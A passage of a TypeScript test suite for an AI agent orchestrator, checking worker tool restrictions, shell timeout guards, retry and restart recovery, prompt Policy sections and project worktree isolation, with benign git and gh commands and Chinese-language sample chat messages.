  const timed = (command: string, args: { timeoutMs?: number; run_in_background?: boolean } = {}) =>
    ({ name: 'bash', arguments: { command, description: 'x', ...args } })
  expect(main(timed('gh api repos/acme/widgets/pulls', { timeoutMs: 120_000 }))).toMatch(/^Reports/)
  expect(main(timed("python3 -c 'import time;time.sleep(240)'", { timeoutMs: 600_000 }))).toMatch(/^Reports/)
  expect(main(timed('gh api repos/acme/widgets/pulls', { timeoutMs: 20_000 }))).toBeUndefined()
  // Under the router preset, the shell moves a command without a timeout to a background job after 5 seconds, and a job
  // wait without one ends after 5 seconds too; a longer job wait waits for nothing that arrives that way.
  expect(main(timed('gh pr checks 7 --watch'))).toBeUndefined()
  expect(main({ name: 'job_output', arguments: { job_id: 'j', wait: true } })).toBeUndefined()
  expect(main({ name: 'job_output', arguments: { job_id: 'j', wait: true, timeout_ms: 30_000 } })).toMatch(/^Reports/)
  expect(main({ name: 'job_output', arguments: { job_id: 'j', wait: true, timeout_ms: 5_000 } })).toBeUndefined()
  expect(main({ name: 'job_output', arguments: { job_id: 'j' } })).toBeUndefined()
  // A main Session created before runs under standard, whose shell waits 60 seconds by default and whose job waits last 30:
  // a command without a timeout runs in the background or names one, and a job wait names one.
  ;(agents.get(runtime.masterId) as unknown as { session: { header: { agentPreset: string } } }).session.header = { agentPreset: 'standard' }
  expect(main(timed('gh pr checks 7 --watch'))).toMatch(/^This shell waits up to 60 seconds by default: pass timeoutMs of at most 30000/)
  expect(main(timed('gh pr checks 7 --watch', { run_in_background: true }))).toBeUndefined()
  expect(main(timed('gh api repos/acme/widgets/pulls', { timeoutMs: 20_000 }))).toBeUndefined()
  expect(main({ name: 'job_output', arguments: { job_id: 'j', wait: true } })).toMatch(/^Reports/)
  expect(main({ name: 'job_output', arguments: { job_id: 'j', wait: true, timeout_ms: 5_000 } })).toBeUndefined()
  // A worker waits for its own work as it needs.
  const { sessionId } = await acceptedTicket()
  expect(guards.get(sessionId)!(bash('sleep 60'))).toBeUndefined()
  // The main Session's role says so.
  expect(masterPrompt).toContain('Worker reports, follow_up notices, new candidates and a background job\'s end, with its output, arrive by themselves as messages')
})

it('reads the main Session\'s preset from a registry with or without presetForSession, and takes standard\'s caps when it cannot', async () => {
  const watch = { name: 'bash', arguments: { command: 'gh pr checks 7 --watch', description: 'x' } }
  const route = { name: 'orchestrator_route', arguments: { decisions: [] } }
  const guard = async (registry: Record<string, unknown>, projections?: Record<string, unknown>) => {
    services.agentPresets = registry
    if (projections) services.sessionProjections = projections; else delete services.sessionProjections
    await (await restart()).ready
    return guards.get(runtime.masterId)!
  }
  // A released DSH's registry has no presetForSession: the projection says standard, so standard's caps apply, and the
  // other tools run.
  let main = await guard({ select: vi.fn() }, { stateOf: vi.fn((_session: unknown, key: string) => key === 'agentPreset' ? 'standard' : undefined) })
  expect(main(route)).toBeUndefined()
  expect(main(watch)).toMatch(/^This shell waits up to 60 seconds by default/)
  // Without the projection either, the preset it was created with counts: the router preset.
  main = await guard({ select: vi.fn() })
  expect([main(route), main(watch)]).toEqual([undefined, undefined])
  // The registry says standard though the Session was created with the router preset: standard's caps apply.
  main = await guard({ select: vi.fn(), presetForSession: () => 'standard' })
  expect(main(watch)).toMatch(/^This shell waits up to 60 seconds by default/)
  // A registry that fails is read as standard, the safer caps, and the guard does not throw.
  main = await guard({ select: vi.fn(), presetForSession: () => { throw new Error('no projection') } })
  expect(main(route)).toBeUndefined()
  expect(main(watch)).toMatch(/^This shell waits up to 60 seconds by default/)
})

it('refuses an ended ticket\'s worker its tools, and restricts the main Session to the tools it may use', async () => {
  const { ticket, sessionId } = await acceptedTicket()
  expect(guards.get(sessionId)!()).toBeUndefined()
  runtime.engine.stopTicket(ticket.id)
  expect(guards.get(sessionId)!()).toBe('Ticket ended; new work needs a new authorized ticket')
  expect(restricts.get(runtime.masterId)).toEqual([{ allow: ['skill', 'bash', 'read', 'read_image', 'job_output', 'job_list', 'job_kill'] }])
  // A worker keeps only the profile's work tools: none that ask a person, change the profile, schedule or start work outside
  // the worker slots, reach other Sessions or edit documents, whenever they were registered.
  expect(restricts.get(sessionId)).toEqual([{ allow: ['read', 'read_image', 'grep', 'bash', 'job_output', 'job_list', 'job_kill', 'web_search', 'skill'] }])
})

it('gives an explicit ticket\'s worker a prompt without the limits of an inferred Mandate', async () => {
  const { sessionId } = await acceptedTicket()
  await runtime.idle()
  expect(sections.get(sessionId)!.text({})).not.toContain(mandateInstructions({ strength: 'inferred' }))
})

it('runs a launch that fails for a passing reason again on the launch backoff three times, then fails its ticket; a failed prepare fails at once', async () => {
  const original = controller.resolveAgent.getMockImplementation()! as (id: string) => Promise<unknown>
  const later = async (now: number) => {
    vi.useFakeTimers({ toFake: ['Date'], now })
    try { await runtime.pump(); await runtime.idle() } finally { vi.useRealTimers() }
  }
  for (const [index, error] of [Object.assign(new Error('Service Unavailable'), { status: 503 }), Object.assign(new Error('read ECONNRESET'), { code: 'ECONNRESET' })].entries()) {
    let tries = 0
    controller.resolveAgent.mockImplementation(async (id: string) => {
      if (String(id).startsWith('worker-')) { tries++; throw error }
      return original(id)
    })
    const { ticket } = await acceptedTicket(feishu(String(30 + index), `@bot 修 ${index}`, { root_id: undefined }))
    await runtime.idle()
    let now = Date.now()
    for (let attempt = 0; attempt < 3; attempt++) {
      expect(runtime.store.tickets.get(ticket.id)!.assignments.at(-1)!.report).toBeUndefined()
      now += 5000 * 2 ** attempt + 1000
      await later(now)
    }
    expect(tries).toBe(4)
    expect(runtime.store.tickets.get(ticket.id)!.assignments.at(-1)!.report).toMatchObject({ state: 'failed' })
    controller.resolveAgent.mockImplementation(original)
  }
  // A prepare command whose output names a passing failure is not run again on its own.
  const runs = () => subprocess.spawn.mock.calls.filter(([spec]) => (spec as { argv: string[] }).argv[0] === 'sh').length
  runtime.store.saveSettings({ ...runtime.store.settings(), executor: { ...runtime.store.settings().executor, prepare: 'exit 3' } })
  answers['sh -c exit 3'] = new Error('fatal: unable to access: The requested URL returned error: 503')
  const before = runs()
  const prepared = await acceptedTicket(feishu('40', '@bot 修 prepare', { root_id: undefined }))
  await runtime.idle()
  expect(runtime.store.tickets.get(prepared.ticket.id)!.assignments.at(-1)!.report).toMatchObject({ state: 'failed', summary: expect.stringContaining('503') })
  expect(runs()).toBe(before + 1)
  // A retry runs the prepare command again, for the directory it left empty was removed; resuming relaunches no failed launch.
  delete answers['sh -c exit 3']
  runtime.executor.resume()
  await runtime.idle()
  expect(runs()).toBe(before + 1)
  runtime.engine.retryTicket(prepared.ticket.id)
  await runtime.idle()
  expect(runs()).toBe(before + 2)
  expect(runtime.store.tickets.get(prepared.ticket.id)!.assignments.at(-1)).toMatchObject({ state: 'running' })
})

it('launches a queued Assignment once when the host resumes, and gives a failed launch\'s slot back', async () => {
  runtime.store.saveSettings({ ...runtime.store.settings(), executor: { ...runtime.store.settings().executor, maxWorkers: 1, prepare: 'exit 3' } })
  answers['sh -c exit 3'] = new Error('fatal: no such clone')
  const failed = await acceptedTicket(feishu('50', '@bot 修 一', { root_id: undefined }))
  await runtime.idle()
  expect(runtime.store.tickets.get(failed.ticket.id)!.assignments.at(-1)!.report).toMatchObject({ state: 'failed' })
  // The failed launch holds no slot: the next ticket launches in the only one.
  delete answers['sh -c exit 3']
  const next = await acceptedTicket(feishu('51', '@bot 修 二', { root_id: undefined }))
  await runtime.idle()
  expect(runtime.store.tickets.get(next.ticket.id)!.assignments.at(-1)).toMatchObject({ state: 'running' })
  // A third waits for the slot; resuming queues its launch again, which runs once the slot frees.
  const queued = await acceptedTicket(feishu('52', '@bot 修 三', { root_id: undefined }))
  await runtime.idle()
  expect(runtime.store.tickets.get(queued.ticket.id)!.assignments.at(-1)).toMatchObject({ state: 'pending' })
  runtime.executor.resume(); runtime.executor.resume()
  const launches = () => deliveries.mock.calls.filter(([call]) => call.sessionId === queued.sessionId).length
  ;(agents.get(next.sessionId)! as { status: string }).status = 'idle'
  await runtime.pump(); await runtime.idle()
  await vi.waitFor(() => expect(runtime.store.tickets.get(queued.ticket.id)!.assignments.at(-1)).toMatchObject({ state: 'running' }))
  expect(launches()).toBe(1)
})

it('shows the settings history when one revision holds values its Source kind no longer accepts, without that revision\'s changes', async () => {
  const settings = runtime.store.settings()
  await runtime.settings.save('executor', { ...settings.executor, maxWorkers: 4 }, runtime.store.blockRevision('executor'), 'panel')
  await runtime.settings.save('executor', { ...runtime.store.settings().executor, maxWorkers: 5 }, runtime.store.blockRevision('executor'), 'panel')
  // A revision the migration left as an earlier version wrote it, which the Feishu kind's schema rejects.
  const revision = runtime.store.get(KV.settings.revision)!
  const stored = runtime.store.get(KV.settings.version(revision - 1))!
  runtime.store.set(KV.settings.version(revision - 1), { ...stored, settings: { ...stored.settings,
    sources: { ...stored.settings.sources, feishu: { enabled: true, config: { readPageSize: 'many' } } } } })
  const history = policyHistory(runtime.store, runtime.sources, policyVersion(runtime.store.settings()))
  expect(history.items.slice(0, 2)).toEqual([expect.objectContaining({ revision, changes: null }), expect.objectContaining({ revision: revision - 1, changes: null })])
  expect(history.items[2]).toMatchObject({ revision: revision - 2 })
})

it('restarts a worker whose shell job the host stop ended with the recovery note, as a worker mid-work', async () => {
  const { ticket, sessionId } = await acceptedTicket()
  await runTool(sessionId, 'orchestrator_report', { state: 'progress', summary: 'running the tests' })
  // Its turn ended with a test run in the background, so it is busy, not waiting.
  jobs.run(sessionId)
  const agent = agents.get(sessionId)! as { status: string }
  agent.status = 'idle'
  ;(runtime as unknown as { ctx: Context }).ctx.emit('agent/status', { agent, status: 'idle' } as never)
  await runtime.idle()
  expect(runtime.store.tickets.get(ticket.id)!.assignments.at(-1)!.report).toMatchObject({ state: 'progress' })
  // The host stops, and its jobs end with it.
  jobs = jobRegistry(); services.jobs = jobs.service
  const next = await restart()
  await next.ready
  const recovered = next.store.tickets.get(ticket.id)!
  expect(recovered.assignments.map(item => item.state)).toEqual(['ended', expect.stringMatching(/^(pending|running)$/)])
  expect(recovered.inputs).toEqual([expect.objectContaining({ kind: 'text', text: expect.stringContaining('host restarted') })])
})

describe('a stop with work in progress', () => {
  it('marks the Assignment interrupted, tells the conversation once, and continues the work on the next start', async () => {
    const { ticket, trigger } = await acceptedTicket()
    const first = runtime.store.tickets.get(ticket.id)!.assignments.at(-1)!
    expect(first.state).toBe('running')
    expect(first.report).toBeUndefined()
    const id = key('interrupted', ticket.id, first.id)
    // A stop stops the effect queue before the Executor, so the notice the Executor queues waits for the next start.
    await runtime.effects.drain()
    await runtime.executor.shutdown()
    // A stop that runs again finds no running Assignment: it records and tells nothing twice.
    await runtime.executor.shutdown()
    const stopped = runtime.store.tickets.get(ticket.id)!
    expect(stopped.assignments.map(item => item.state)).toEqual(['ended', 'pending'])
    expect(stopped.assignments[0]).toMatchObject({ endedReason: 'hostRestarted' })
    expect(stopped.inputs).toEqual([expect.objectContaining({ kind: 'text', text: expect.stringContaining('host restarted') })])
    expect(runtime.store.receipts.get(id)).toMatchObject({ status: 'pending', kind: 'notice', ticketId: ticket.id,
      channel: trigger.channel, text: expect.stringContaining('自动继续') })
    expect(outboxRows(runtime, id)).toBe(1)
    // The next start sends the queued notice and launches the replacement Assignment, without telling the person again.
    const next = await restart()
    // The Source kinds are normally registered by plugins, which unit tests stand in for before the start finishes.
    next.sources.register(feishuKind); next.sources.register(githubKind)
    await next.ready; await next.sendReplies()
    // The queued launch runs too, so the work really continues by itself rather than only the notice going out.
    await next.effects.idle()
    expect(next.store.receipts.get(id)).toMatchObject({ status: 'sent' })
    expect(next.store.tickets.get(ticket.id)!.assignments.map(item => item.state)).toEqual(['ended', 'running'])
    expect(outboxRows(next, id)).toBe(1)
  })
  it('marks a worker that reported progress with a question as interrupted, and asks that question again', async () => {
    const { ticket, trigger, sessionId } = await acceptedTicket()
    await runTool(sessionId, 'orchestrator_report', { state: 'progress', summary: '改到一半', human_action: '要不要连桌面端一起改？' })
    const asked = runtime.store.tickets.get(ticket.id)!.attention!
    const reply = key('attention-reply', asked.id)
    const notice = key('interrupted', ticket.id, runtime.store.tickets.get(ticket.id)!.assignments.at(-1)!.id)
    expect(runtime.store.receipts.get(reply)).toBeUndefined()
    await runtime.effects.drain()
    await runtime.executor.shutdown()
    const stopped = runtime.store.tickets.get(ticket.id)!
    // A question is not only a result of a finished turn: a replacement Assignment starts over and would never send it.
    expect(stopped.assignments.map(item => item.state)).toEqual(['ended', 'pending'])
    expect(stopped.assignments[0]).toMatchObject({ report: { state: 'progress' } })
    expect(stopped.attention).toMatchObject({ id: asked.id, question: '要不要连桌面端一起改？' })
    expect(runtime.store.receipts.get(reply)).toMatchObject({ kind: 'reply', purpose: 'attention', text: '要不要连桌面端一起改？',
      channel: trigger.channel })
    expect(runtime.store.receipts.get(notice)).toMatchObject({ kind: 'notice', ticketId: ticket.id })
    expect([outboxRows(runtime, reply), outboxRows(runtime, notice)]).toEqual([1, 1])
    // The notice is queued before the question it left open, so a person reads why the work stopped before being asked.
    const queued = (runtime.store.db.prepare('SELECT id FROM outbox ORDER BY rowid').all() as { id: string }[]).map(row => row.id)
    expect(queued.indexOf(notice)).toBeLessThan(queued.indexOf(reply))
  })
  it('marks a ticket interrupted while its worker works on a person\'s message that arrived after its report', async () => {
    const { ticket, sessionId } = await acceptedTicket()
    await runTool(sessionId, 'orchestrator_report', { state: 'blocked', summary: '卡住了，需要你定' })
    await receive(feishu('2', '继续吧', { root_id: 'om_1' }))
    const working = runningAssignment(runtime.store.tickets.get(ticket.id)!)!
    // The person's message reached the worker after the report, so the ticket is working again, not waiting for a person.
    expect(working.deliveredAt! >= working.report!.at).toBe(true)
    await runtime.effects.drain()
    await runtime.executor.shutdown()
    expect(runtime.store.tickets.get(ticket.id)!.assignments.map(item => item.state)).toEqual(['ended', 'pending'])
    expect(runtime.store.receipts.get(key('interrupted', ticket.id, working.id))).toMatchObject({ kind: 'notice' })
  })
  it('leaves alone a ticket its worker already handed to a person, whose question a stop does not interrupt', async () => {
    const { ticket, sessionId } = await acceptedTicket()
    await runTool(sessionId, 'orchestrator_report', { state: 'blocked', summary: '需要你定一下颜色' })
    const id = key('interrupted', ticket.id, runtime.store.tickets.get(ticket.id)!.assignments.at(-1)!.id)
    await runtime.effects.drain()
    await runtime.executor.shutdown()
    expect(runtime.store.tickets.get(ticket.id)!.assignments.map(item => item.state)).toEqual(['running'])
    expect(runtime.store.receipts.get(id)).toBeUndefined()
  })
})

describe('a restart with a question waiting for a person', () => {
  it('sends the blocked worker\'s question once, and keeps its Session instead of restarting the Assignment', async () => {
    const { ticket, trigger, sessionId } = await acceptedTicket()
    await runTool(sessionId, 'orchestrator_report', { state: 'blocked', summary: '需要你定一下', human_action: '下拉框要不要也改？' })
    const attention = runtime.store.tickets.get(ticket.id)!.attention!
    const id = key('attention-reply', attention.id)
    // No answer reaches the question: the main Session sends it, or the restart does.
    expect(runtime.store.receipts.get(id)).toBeUndefined()
    runtime.executor.resume()
    runtime.executor.resume()
    await runtime.sendReplies()
    expect(runtime.store.receipts.get(id)).toMatchObject({ status: 'sent', purpose: 'attention', text: '下拉框要不要也改？',
      channel: trigger.channel })
    expect(outboxRows(runtime, id)).toBe(1)
    // The question is the worker's result, so the Assignment keeps running under the same Session.
    const kept = runtime.store.tickets.get(ticket.id)!
    expect(kept.assignments.map(item => item.state)).toEqual(['running'])
    expect(kept.assignments[0]!.endedReason).toBeUndefined()
    expect(kept.inputs.filter(input => input.kind === 'text')).toEqual([])
  })
  it('asks nothing again when a person\'s message reached the ticket after the question', async () => {
    const { ticket, sessionId } = await acceptedTicket()
    await runTool(sessionId, 'orchestrator_report', { state: 'blocked', summary: '要定颜色', human_action: '用深色还是浅色？' })
    const asked = runtime.store.tickets.get(ticket.id)!.attention!
    const reply = key('attention-reply', asked.id)
    const answer = feishu('2', '用深色', { root_id: 'om_1' })
    await receive(answer)
    // The answer arrived after the question and reached the worker: that is what makes asking again talk past the person.
    const delivered = () => runtime.store.tickets.get(ticket.id)!.inputs
      .filter(input => input.kind === 'trigger' && input.triggerId === answer.id && input.deliveredTo)
    expect(delivered()).toHaveLength(1)
    const replaced = runningAssignment(runtime.store.tickets.get(ticket.id)!)!
    expect(replaced.deliveredAt! >= replaced.report!.at).toBe(true)
    runtime.executor.resume()
    await runtime.sendReplies()
    expect(runtime.store.receipts.get(reply)).toBeUndefined()
    expect(outboxRows(runtime, reply)).toBe(0)
    // The message itself is not lost in the restart: it is the ticket's, delivered to the Assignment it replaced.
    const kept = runtime.store.tickets.get(ticket.id)!
    expect(kept.inputs.filter(input => input.kind === 'trigger' && input.triggerId === answer.id)).toHaveLength(1)
    expect(delivered()).toHaveLength(1)
  })
})

it('creates an Executor Session under the bundle\'s worker preset, and the main Session under its router preset', async () => {
  const { sessionId } = await acceptedTicket()
  const created = controller.create.mock.calls.map(([options]) => options as { sessionId: string; agentPreset: string })
  expect(created.find(options => options.sessionId === sessionId)).toMatchObject({ agentPreset: 'dsh-superagent-worker' })
  expect(created.find(options => options.sessionId === runtime.masterId)).toMatchObject({ agentPreset: 'dsh-superagent-router' })
})

it('selects its own preset again for a main Session or worker a person switched before its first turn, and not after it', async () => {
  const { sessionId } = await acceptedTicket()
  // DSH's preset registry, which takes a selection only before a Session's first turn.
  const started = new Set<string>()
  const presets = { select: vi.fn(async (agent: { id: string }, preset: string) => {
    if (started.has(agent.id)) throw Object.assign(new Error('This session has already started'), { code: 'agent-preset/locked' })
    return preset
  }) }
  services.agentPresets = presets
  await (await restart()).ready
  const emit = (sessionId: string, preset: string) => (runtime as unknown as { ctx: Context }).ctx.emit('agent-preset/selected', sessionId, preset)
  // A person opened the blank main Session in DSH's Web UI, which selected the default preset for it.
  emit(runtime.masterId, 'standard')
  await vi.waitFor(() => expect(presets.select).toHaveBeenCalledWith(agents.get(runtime.masterId), 'dsh-superagent-router'))
  // Its own preset, which that selection announces the same way, is left alone.
  presets.select.mockClear()
  emit(runtime.masterId, 'dsh-superagent-router'); await Promise.resolve()
  expect(presets.select).not.toHaveBeenCalled()
  emit(sessionId, 'standard')
  await vi.waitFor(() => expect(presets.select).toHaveBeenCalledWith(agents.get(sessionId), 'dsh-superagent-worker'))
  // Another Session is not one of dsh-superagent's.
  presets.select.mockClear()
  emit('someone-else', 'standard'); emit('worker-nothing', 'standard'); await Promise.resolve()
  expect(presets.select).not.toHaveBeenCalled()
  // After its first turn the registry refuses any selection, which changes nothing and is not an error.
  started.add(runtime.masterId)
  emit(runtime.masterId, 'standard')
  await vi.waitFor(() => expect(presets.select).toHaveBeenCalledTimes(1))
  await expect(presets.select.mock.results[0]!.value).rejects.toMatchObject({ code: 'agent-preset/locked' })
})

it('gives a subagent of a worker only the worker\'s work tools, and none once the ticket ended', async () => {
  const { ticket, sessionId } = await acceptedTicket()
  // DSH creates the subagent under the standard preset, with the worker's Session as its parent.
  await (controller.create as (options: { sessionId: string }) => Promise<void>)({ sessionId: 'child-1' })
  const child = agents.get('child-1')! as unknown as { session: { header: { parentSession?: string } } }
  child.session.header = { parentSession: sessionId }
  await (runtime as unknown as { ctx: Context }).ctx.parallel('agent/created', { agent: child } as never)
  expect(restricts.get('child-1')).toEqual([{ allow: ['read', 'read_image', 'grep', 'bash', 'job_output', 'job_list', 'job_kill', 'web_search', 'skill'] }])
  expect(guards.get('child-1')!()).toBeUndefined()
  runtime.engine.stopTicket(ticket.id)
  expect(guards.get('child-1')!()).toBe('Ticket ended; new work needs a new authorized ticket')
  // Another Session's subagent is left as it is.
  await (controller.create as (options: { sessionId: string }) => Promise<void>)({ sessionId: 'child-2' })
  const other = agents.get('child-2')! as unknown as { session: { header: { parentSession?: string } } }
  other.session.header = { parentSession: 'someone-else' }
  await (runtime as unknown as { ctx: Context }).ctx.parallel('agent/created', { agent: other } as never)
  expect(restricts.get('child-2')).toBeUndefined()
})

it('gives a subagent of a worker\'s subagent the same work tools and guard', async () => {
  const { ticket, sessionId } = await acceptedTicket()
  const create = controller.create as (options: { sessionId: string }) => Promise<void>
  const created = (runtime as unknown as { ctx: Context }).ctx
  for (const [id, parent] of [['child-1', sessionId], ['grandchild-1', 'child-1']] as const) {
    await create({ sessionId: id })
    const agent = agents.get(id)! as unknown as { session: { header: { parentSession?: string } } }
    agent.session.header = { parentSession: parent }
    await created.parallel('agent/created', { agent } as never)
  }
  expect(restricts.get('grandchild-1')).toEqual([{ allow: ['read', 'read_image', 'grep', 'bash', 'job_output', 'job_list', 'job_kill', 'web_search', 'skill'] }])
  runtime.engine.stopTicket(ticket.id)
  expect(guards.get('grandchild-1')!()).toBe('Ticket ended; new work needs a new authorized ticket')
})

it('gives the Assignment a restart starts the messages the replaced one had delivered but no step took, once', async () => {
  const { ticket, sessionId } = await acceptedTicket()
  // A follow-up reaches the worker mid-turn, and the process stops before a step took it: DSH disposes the worker's agent
  // with its inbox.
  await receive(feishu('2', '另外改一下按钮', { root_id: 'om_1' }))
  const sent = () => deliveries.mock.calls.filter(([call]) => call.sessionId === sessionId && call.text.includes('另外改一下按钮')).length
  expect(sent()).toBe(1)
  const inbox = (agents.get(sessionId)! as unknown as { inbox: { nextTurn: unknown[]; nextStep: unknown[] } }).inbox
  inbox.nextTurn.length = 0; inbox.nextStep.length = 0
  const next = await restart()
  await next.ready; await next.idle()
  expect(next.store.tickets.get(ticket.id)!.assignments.map(item => item.state)).toEqual(['ended', 'running'])
  expect(sent()).toBe(2)
})

it('ends the main Session\'s prompt with its Policy section, each rule on one line, and says orchestrator_eval holds no rules', async () => {
  const settings = runtime.store.settings()
  const rules = settings.policy.rules.map(rule => rule.id === 'copy'
    ? { ...rule, name: 'Copy\nfixes', instruction: 'Fix typos.\n- Keep the tone.\n\n## Not a heading' } : rule)
  await runtime.settings.save('policy', { ...settings.policy, rules }, runtime.store.blockRevision('policy'), 'panel')
  const prompt = (sections.get(runtime.masterId)!.text as (context: object) => string)({})
  const policy = prompt.slice(prompt.indexOf('## Policy'))
  // Nothing follows the section, whose lines after its head are exactly the enabled rules.
  expect(policy.trimEnd().split('\n').slice(2)).toEqual(runtime.store.settings().policy.rules.filter(rule => rule.enabled)
    .map(rule => rule.id === 'copy' ? '- Copy fixes (copy): Fix typos. - Keep the tone. ## Not a heading' : `- ${rule.name} (${rule.id}): ${rule.instruction}`))
  expect(prompt.indexOf('## Policy')).toBeGreaterThan(prompt.indexOf('Execution environment'))
  expect((tools.get(runtime.masterId)!.get('orchestrator_eval') as unknown as { description: string }).description).not.toMatch(/rules/)
})

it('keeps the Policy the main Session judges by in its prompt, after admission and the rest, as the latest save left it', async () => {
  const prompt = () => (sections.get(runtime.masterId)!.text as (context: object) => string)({})
  const policy = () => { const text = prompt(), at = text.indexOf('## Policy'); return text.slice(at, text.indexOf('\n\n', at)) }
  const settings = runtime.store.settings()
  const line = (rule: { id: string; name: string; instruction: string }) => `- ${rule.name} (${rule.id}): ${rule.instruction}`
  expect(prompt().indexOf('## Policy')).toBeGreaterThan(prompt().indexOf('Assess proactive candidates yourself'))
  expect(policy().split('\n').filter(item => item.startsWith('- '))).toEqual(settings.policy.rules.filter(rule => rule.enabled).map(line))
  expect(policy()).toContain(`Policy version ${policyVersion(settings)}; accept mode ${settings.eval.mode}.`)
  // The rules govern proactive candidates only; read beside an explicit request, they must not be taken to refuse it.
  expect(policy()).toContain('The accept mode and the rules decide proactive candidates only: an explicit request is routed as dispatch says, in any mode and whatever the rules.')
  // A save changes it from the next request: one rule disabled, the other's instruction changed.
  const rules = settings.policy.rules.map(rule => rule.id === 'copy' ? { ...rule, instruction: `${rule.instruction} Keep it short.` } : { ...rule, enabled: false })
  await runtime.settings.save('policy', { ...settings.policy, rules }, runtime.store.blockRevision('policy'), 'panel')
  const saved = runtime.store.settings()
  expect(policy()).toContain(`Policy version ${policyVersion(saved)}`)
  expect(policy().split('\n').filter(item => item.startsWith('- '))).toEqual(rules.filter(rule => rule.enabled).map(line))
  // With no rule enabled, a proactive candidate can only be ignored.
  await runtime.settings.save('policy', { ...saved.policy, rules: rules.map(rule => ({ ...rule, enabled: false })) }, runtime.store.blockRevision('policy'), 'panel')
  expect(policy()).toContain('No rule is enabled: a proactive candidate can only be ignored.')
  expect(policy()).toContain('The accept mode and the rules decide proactive candidates only')
})

describe('project-scoped execution wiring', { timeout: 30_000 }, () => {
  const root = () => join(directory, 'work')
  const projectPath = () => join(root(), 'widgets')
  /** Writes the index snapshot the Runtime's installed index loads, then installs it on the test context. */
  const index = (projects: { name: string; aliases?: string[] }[] = [{ name: 'widgets', aliases: ['小部件'] }]) => {
    const generatedAt = new Date().toISOString()
    writeFileSync(join(directory, 'projects.json'), JSON.stringify({ generatedAt, root: root(), skipped: [],
      projects: projects.map(project => ({ name: project.name, path: projectPath(), commonDir: join(projectPath(), '.git'),
        head: 'head-1', branch: 'master', ...project.aliases ? { aliases: project.aliases } : {} })) }))
    // The resolver reads the hand-maintained alias table, not the aliases the snapshot repeats for display.
    writeFileSync(join(directory, 'projects-aliases.json'), JSON.stringify(Object.fromEntries(
      projects.flatMap(project => (project.aliases ?? []).map(alias => [alias, project.name])))))
    installProjectIndex(context, new ProjectIndex({ stateDir: directory, root }))
  }
  /** The git answers a worktree of the indexed project needs, so its launch succeeds. */
  const gitAnswers = (target: string) => {
    answers[`git -C ${projectPath()} worktree prune`] = ''
    answers[`git -C ${projectPath()} rev-parse HEAD`] = 'head-1\n'
    answers[`git -C ${projectPath()} worktree add --detach ${target} head-1`] = ''
    answers[`git -C ${target} rev-parse --show-toplevel`] = `${target}\n`
    answers[`git -C ${target} rev-parse --git-common-dir`] = `${join(projectPath(), '.git')}\n`
  }

  it('records the project an accept names, with the basis code computed from the message', async () => {
    index()
    const trigger = feishu('31', '@bot 小部件 里的按钮文案改一下')
    await receive(trigger)
    const result = await route({ kind: 'accept', trigger_id: trigger.id, title: '改按钮文案',
      worktree_name: 'rename-button', acknowledgement: '收到。', project: 'widgets' })
    const ticket = runtime.store.tickets.get((result.ticket as { ticket_id: string }).ticket_id)!
    expect(ticket.project).toMatchObject({ name: 'widgets', path: projectPath(), commonDir: join(projectPath(), '.git'), basis: 'named' })
    // Persisted, not only returned: the record is what the panel and the next launch read.
    expect(runtime.store.tickets.get(ticket.id)!.project).toMatchObject({ name: 'widgets', basis: 'named' })
  })

  it('records the project the assessment names through orchestrator_eval_decide too', async () => {
    index()
    runtime.store.saveSettings({ ...runtime.store.settings(), eval: { ...runtime.store.settings().eval, mode: 'auto' } })
    const trigger = feishu('32', '小部件 的图标颜色不对', { mentions: [] })
    await receive(trigger)
    await runTool(runtime.masterId, 'orchestrator_eval', { trigger_id: trigger.id })
    const accepted = await runTool(runtime.masterId, 'orchestrator_eval_decide', { trigger_id: trigger.id, decision: 'accept', title: '图标颜色',
      worktree_name: 'icon-color', scope: 'bug', reason: 'reported defect', intent_evidence: 'quoted', project: 'widgets',
      rule_assessments: [{ rule_id: 'copy', matched: true, reason: 'copy' }, { rule_id: 'visual', matched: true, reason: 'visual' },
        { rule_id: 'repository', matched: false, reason: 'not repository management' }],
      direction: { implementation_requested: true, target_basis: 'specified', requires_design_decision: false, evidence: 'quoted' } }) as { ticket: { ticket_id: string } }
    expect(runtime.store.tickets.get(accepted.ticket.ticket_id)!.project).toMatchObject({ name: 'widgets', basis: 'named' })
  })

  it('records the project a person\'s addressed request names when the code accepts it for them', async () => {
    index()
    const trigger = feishu('34', '@bot 小部件 的 README 里有没有部署说明')
    await receive(trigger)
    const accepted = await route({ kind: 'ignore', trigger_id: trigger.id, reason: 'a read-only question' })
    const ticket = runtime.store.tickets.get((accepted.ticket as { ticket_id: string }).ticket_id)!
    // The code built this accept, so only the request's own words could name the project: the resolver decides it, and the
    // accept hands that name to the engine rather than leaving the record empty.
    expect(ticket.project).toMatchObject({ name: 'widgets', basis: 'named' })
  })

  it('resolves a project the request names outright, with no alias for it', async () => {
    index([{ name: 'tap.e.weibo.com' }])
    const trigger = feishu('38', '@bot 看一下 tap.e.weibo.com 这个项目的 README 里有没有部署说明')
    await receive(trigger)
    const accepted = await route({ kind: 'ignore', trigger_id: trigger.id, reason: 'a read-only question' })
    const ticket = runtime.store.tickets.get((accepted.ticket as { ticket_id: string }).ticket_id)!
    // The request's words count a project's own name as much as an alias: a code-built accept has no model to name it.
    expect(ticket.project).toMatchObject({ name: 'tap.e.weibo.com', basis: 'named' })
  })

  it('fails a ready report when the worker changed the project main copy', async () => {
    index()
    const trigger = feishu('43', '@bot 小部件 里的按钮文案改一下')
    await receive(trigger)
    const result = await route({ kind: 'accept', trigger_id: trigger.id, title: '改按钮文案', worktree_name: 'rename-copy',
      acknowledgement: '收到。', project: 'widgets' })
    const ticket = runtime.store.tickets.get((result.ticket as { ticket_id: string }).ticket_id)!
    gitAnswers(ticket.execution!.writeRoot!)
    answers[`git -C ${projectPath()} rev-parse --show-toplevel`] = `${projectPath()}\n`
    answers[`git -C ${projectPath()} rev-parse --git-common-dir`] = `${join(projectPath(), '.git')}\n`
    // The worker edited a file in the copy it may only read.
    answers[`git -C ${projectPath()} status --porcelain`] = ' M file.txt\n'
    await runtime.idle()
    // The accept may have launched before these answers existed; launch again so the worker session really starts.
    const stored = runtime.store.tickets.get(ticket.id)!
    runtime.executor.start(stored, stored.assignments.at(-1)!)
    await runtime.idle()
    const reported = await runTool(`worker-${ticket.id}`, 'orchestrator_report', { state: 'ready', summary: 'done' })
    expect(reported).toMatchObject({ reported: true, state: 'failed', main_copy_changes: [' M file.txt'] })
    const failed = runtime.store.tickets.get(ticket.id)!.assignments.at(-1)!.report
    expect(failed).toMatchObject({ state: 'failed', summary: expect.stringContaining('main copy of widgets') })
    expect(failed!.summary).toContain('work belongs in')
  })

  /**
   * A Ticket from before projects were recorded: accepted while no index existed, so it records no project and works in a
